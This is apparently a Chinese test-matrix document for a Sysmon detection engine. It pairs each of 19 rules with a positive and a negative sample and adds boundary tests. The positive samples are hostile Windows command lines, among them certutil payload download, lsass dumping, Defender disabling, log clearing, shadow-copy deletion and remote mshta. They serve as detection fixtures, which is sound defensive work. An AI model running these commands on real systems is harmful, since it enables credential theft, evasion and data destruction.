# S8 · 19 条规则正/负样本矩阵（v2 §S8.2）

> 代码：`tests/test_s8_rule_matrix.py`（每条规则 1 正 + 1 负，负样本**只改一个条件**，
> 由 `test_each_negative_differs_by_exactly_one_condition` 强制校验）。
> 对应实现：`core/rules_win.py`（逐行镜像 `computer/Sysmon-Collector.ps1` 的 `$script:Rules`）。
> 判定口径：`match_rule(rule, event)` 必须为 True/False，且命中时 `evaluate()` 的
> `rule_name` / `level` / `technique` / `detail` 与 v1 文案逐字一致。

| 规则 | 事件ID | 正样本 | 负样本 | 负样本差在哪一个条件 |
|---|---|---|---|---|
| R1 | 1 | `WINWORD.EXE` → `powershell.exe`（命中） | 同子进程，父进程改成 `explorer.exe` | 父进程从 Office 改成 explorer |
| R2 | 1 | `powershell -nop -enc SQBFAFgA`（命中） | `powershell -File C:\Ops\x.ps1` | 去掉 `-enc`，改成普通脚本文件 |
| R3 | 1 | `certutil -urlcache -f http://…/payload.exe`（命中） | `certutil -decode a.b64 a.exe` | 去掉 `-urlcache`，改成 base64 解码 |
| R4 | 1 | `reg add HKLM\…\CurrentVersion\Run /v Updater`（命中） | `reg add HKLM\SOFTWARE\Vendor /v Name` | 注册表路径不含 `\Run` |
| R5 | 11 | `…\Start Menu\Programs\Startup\evil.exe`（命中） | 同一路径，扩展名改成 `.txt` | 扩展名从 `.exe` 改成 `.txt`（非可执行） |
| R6 | 3 | 非系统进程 `a.exe` → `198.51.100.9:4444`（命中） | 同一连接，端口改成 `443` | 端口不在非常规端口集合内 |
| R7 | 7 | `C:\Users\u\AppData\Local\Temp\evil.dll`（命中） | `C:\Program Files\App\evil.dll` | 加载路径不在 Temp/Downloads |
| R8 | 1 | `Set-MpPreference -DisableRealtimeMonitoring $true`（命中） | `Set-MpPreference -EnableRealtimeMonitoring $true` | `-Disable` 改成 `-Enable` |
| R9 | 1 | `wevtutil cl Security`（命中） | `wevtutil qe Security /c:5` | `cl`（清日志）改成 `qe`（查询） |
| R10 | 1 | `vssadmin delete shadows /all /quiet`（命中） | `vssadmin list shadows` | `delete` 改成 `list` |
| R11 | 1 | `whoami /priv`（命中） | `whoami` | 去掉 `/priv` 参数 |
| R12 | 1 | `procdump64.exe -ma lsass.exe …`（命中） | `procdump64.exe -ma notepad.exe …` | 转储目标从 lsass 改成 notepad |
| R13 | 1 | `winrs -r:server01 cmd.exe /c whoami`（命中） | `winrs server01 cmd.exe /c whoami` | 去掉远程参数 `-r:` |
| R14 | 1 | `mshta http://198.51.100.7/a.hta`（命中） | `mshta C:\Users\Public\local.hta` | 远程 URL 改成本地文件 |
| R15 | 1 | `attrib +h +s backdoor.exe`（命中） | `attrib +h backdoor.exe` | 去掉 `+s`（系统属性） |
| R16 | 13 | `HKCU\…\CurrentVersion\Run\Updater`（命中） | `HKCU\…\CurrentVersion\RunX\Updater` | `Run` 改成 `RunX`（非自启动位） |
| R17 | 8 | 临时目录进程 → `lsass.exe`（命中） | 同来源 → `notepad.exe` | 目标不是高价值进程，且来源不在临时目录 |
| R18 | 10 | 非系统进程读 lsass，`GrantedAccess=0x1410`（命中） | 同一事件，`GrantedAccess=0x1000` | 无读取/查询权限位 |
| R19 | 25 | `Type=Image is replaced`（命中） | `Type=Image is modified` | 篡改类型不在 `replaced/locked/…` 关键词表 |

**结论：19/19 行正样本命中、负样本不命中。** 另由
`test_positive_and_negative_for_all_19_rules` 一次性复核全部 38 组断言，
由 `test_matrix_has_19_rows` / `test_each_negative_differs_by_exactly_one_condition`
保证矩阵结构与“只差一个条件”。

---

## 5 组边界用例（`tests/test_s8_boundaries.py`）

| # | 组 | 覆盖 | 结果 |
|---|---|---|---|
| 1 | `CmdScan` 长度 | 399 / 400 / 401 / 4096 / 1 MB；断言 400 之后仍被扫描、`cmd_scan` 完整、展示字段仍 600 截断 | ✅ 5 个参数化用例全过（P0-4 回归） |
| 2 | `GrantedAccess` | `0x1410` 命中；`0x1000` 不命中；十六进制大小写等价；非 lsass/系统来源白名单 | ⚠ 见下方冲突说明 |
| 3 | 端口集合 | 集合内 9 个全命中；集合外 13 个全不命中；相邻边界 21/22、11211/11212；非数字端口不命中 | ✅ |
| 4 | ReDoS | 19 条规则各 1 MB 最坏输入，`time.perf_counter` 断言单规则 < 100 ms | ✅ 干净子进程实测 R3≈79–88 ms（其余更低），全引擎 1 MB < 2 s |
| 5 | 脏数据 | 空 `CommandLine`、字段 `None`、`None` 映射、非字符串值、5 种非法 XML | ✅ 规则层不抛未捕获异常；XML 层抛可捕获的 `CollectorParseError` |

### ⚠ 第 2 组与任务书的冲突（不得静默当作“已满足”）

任务卡 S8.2 写的是：`0x1410`（命中）/ **`0x143a`（命中）** / `0x1000`（不命中）/
**十进制与十六进制两种字面量写法结果等价**。

实测 v1 权威实现与 v2 逐字一致的实现**不满足后两点**：

* `computer/Sysmon-Collector.ps1:457` 的正则为
  `(?i)(0x10$|0x410|0x1410|0x1F0FFF|0x1FFFFF|0x1010)`；
* `0x143a` 不匹配以上任一分支 → 不命中；基线 `docs/v2/baseline/replay.json`
  的 `R18:1` 只有 `0x1410` 那条贡献命中，也印证 0x143a 不命中；
* 十进制 `5136`（== `0x1410`）不匹配任何 `0x…` 字面量 → 不命中；
  `0x1000` 与十进制 `4096` 都“不命中”，只有负值在两种写法下等价。

**处置**：S8 无权改业务代码（任务卡明确禁止），v2 的目标是“与 v1 等价迁移”，
因此测试锁定**实际 v1 行为**（`0x143a`、`5136` 均不命中），把该冲突作为
**已知未测/未满足项**列入 `docs/v2/test-report.md`，并给出“若要让其命中所需的
业务代码变更（属于 v3）”。**没有**为了让矩阵好看而修改规则或伪造断言。
